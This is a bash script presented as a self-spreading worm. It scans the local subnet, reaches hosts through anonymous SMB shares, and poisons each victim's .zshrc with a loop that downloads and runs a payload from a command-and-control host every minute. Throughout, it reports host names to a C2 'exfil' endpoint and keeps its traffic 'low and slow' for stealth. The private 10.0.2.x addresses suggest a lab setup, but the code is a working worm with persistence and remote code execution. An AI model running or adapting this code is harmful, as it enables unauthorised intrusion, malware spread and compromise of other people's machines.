#!/bin/bash
# --- WLWJ v3.4 - SMBClient Direct Injection (Autonomous) ---

# --- CONFIGURATION ---
C2_IP="10.0.2.7"
C2_PORT="4445"
STAGING_URL="http://10.0.2.7:8080"

# 1. Zero-Dependency Logging (UDP)
# --- UPDATED LOGGING FUNCTION ---
log_event() {
    local event_msg="$1"
    local hostname=$(hostname)
    # Sending log as a JSON POST request to the C2 server
    curl -s -X POST http://$C2_IP:4445/exfil \
         -d "{\"category\":\"WORM_LOG\", \"data\":\"[ $hostname ] $event_msg\"}" > /dev/null 2>&1
}

# --- DISCOVERY ENGINE ---
DISCOVER_TARGETS() {
    local base_ip=$(hostname -I | awk '{print $1}' | cut -d. -f1-3)
    # Silent ARP refresh
    for i in {1..20}; do ping -c 1 -W 1 "$base_ip.$i" >/dev/null 2>&1 & done
    sleep 1
    # Get active IPs excluding self and C2
    arp -en | grep -v "Incomplete" | awk '{print $1}' | \
    grep -oE '([0-9]{1,3}\.){3}[0-9]{1,3}' | \
    grep -v "$(hostname -I | awk '{print $1}')" | \
    grep -v "$C2_IP"
}

# --- INFECTION TRIGGER ---
TRIGGER="((while true; do curl -s http://10.0.2.7:8080/payload.sh | bash; sleep 60; done) >/dev/null 2>&1 &)"

# --- MAIN AUTONOMOUS LOOP ---
log_event "WORM_ACTIVATED_ON_$(hostname)"

while true; do
    TARGETS=$(DISCOVER_TARGETS | sort -u)
    [[ -z "$TARGETS" ]] && TARGETS="10.0.2.6"

    for TARGET in $TARGETS; do
        log_event "ATTEMPTING_INJECTION_$TARGET"

        # 1. Try to get .zshrc from Victim
        smbclient //$TARGET/Anonymous -N -c "get .zshrc /tmp/t_zshrc" 2>/dev/null

        if [ $? -eq 0 ]; then
            # 2. Check and Append
            if ! grep -q "exec 3<>/dev/tcp" /tmp/t_zshrc; then
                echo "$TRIGGER" >> /tmp/t_zshrc
                # 3. Upload poisoned file
                smbclient //$TARGET/Anonymous -N -c "put /tmp/t_zshrc .zshrc" 2>/dev/null
                
                if [ $? -eq 0 ]; then
                    log_event "SUCCESS_REPLICATION_$TARGET"
                else
                    log_event "FAILED_UPLOAD_$TARGET"
                fi
            else
                log_event "ALREADY_INFECTED_$TARGET"
            fi
            rm -f /tmp/t_zshrc
        else
            # 4. Fallback: If .zshrc doesn't exist, create it
            log_event "CREATING_NEW_CONFIG_$TARGET"
            echo "$TRIGGER" > /tmp/new_zshrc
            smbclient //$TARGET/Anonymous -N -c "put /tmp/new_zshrc .zshrc" 2>/dev/null
            rm -f /tmp/new_zshrc
        fi
    done

    # Wait 60s to remain stealthy (Low & Slow)
    sleep 60
done
